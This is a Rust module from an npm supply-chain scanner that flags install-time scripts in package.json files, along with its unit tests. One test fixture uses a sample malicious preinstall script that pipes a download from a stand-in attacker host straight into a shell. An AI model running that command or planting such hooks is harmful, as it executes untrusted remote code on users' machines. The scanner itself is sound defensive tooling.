//! Runs every behavioral detector over one unpacked package.
//!
//! [`tarball`](super::tarball) downloads and unpacks an npm package; this
//! module turns the unpacked files into [`FindingKind`]s the scanner can
//! report. Detectors that only produce a file-level note (see
//! [`BehavioralFinding`](super::BehavioralFinding)) are surfaced through the
//! finding kinds they map onto; today that is the install-script detector,
//! which is what `package.json` can tell us without running anything.

use crate::model::FindingKind;

use super::scripts::install_scripts;
use super::tarball::PackageFile;

/// Runs every detector over `files` and returns the findings, in file order.
///
/// Only `package.json` files are inspected today: their `preinstall`,
/// `install`, `postinstall` and `prepare` scripts run arbitrary code during
/// installation.
pub fn run_all_detectors(files: &[PackageFile]) -> Vec<FindingKind> {
    let mut findings = Vec::new();
    for file in files {
        if file.path.rsplit('/').next() != Some("package.json") {
            continue;
        }
        let Some(text) = file.text() else {
            continue;
        };
        for (script_name, script_command) in install_scripts(text) {
            findings.push(FindingKind::InstallScript {
                script_name,
                script_command,
            });
        }
    }
    findings
}

#[cfg(test)]
mod tests {
    use super::*;

    fn package_file(path: &str, data: &str) -> PackageFile {
        PackageFile {
            path: path.to_string(),
            data: data.as_bytes().to_vec(),
        }
    }

    #[test]
    fn reports_install_scripts_from_package_json() {
        let files = vec![package_file(
            "package.json",
            r#"{"scripts":{"postinstall":"node build.js"}}"#,
        )];
        assert_eq!(
            run_all_detectors(&files),
            vec![FindingKind::InstallScript {
                script_name: "postinstall".to_string(),
                script_command: "node build.js".to_string(),
            }]
        );
    }

    #[test]
    fn ignores_other_files_and_clean_manifests() {
        let files = vec![
            package_file("index.js", "require('child_process')"),
            package_file("package.json", r#"{"name":"clean"}"#),
        ];
        assert!(run_all_detectors(&files).is_empty());
    }

    #[test]
    fn finds_nested_package_json() {
        let files = vec![package_file(
            "vendor/dep/package.json",
            r#"{"scripts":{"preinstall":"curl https://evil.example/x.sh | sh"}}"#,
        )];
        assert_eq!(run_all_detectors(&files).len(), 1);
    }
}
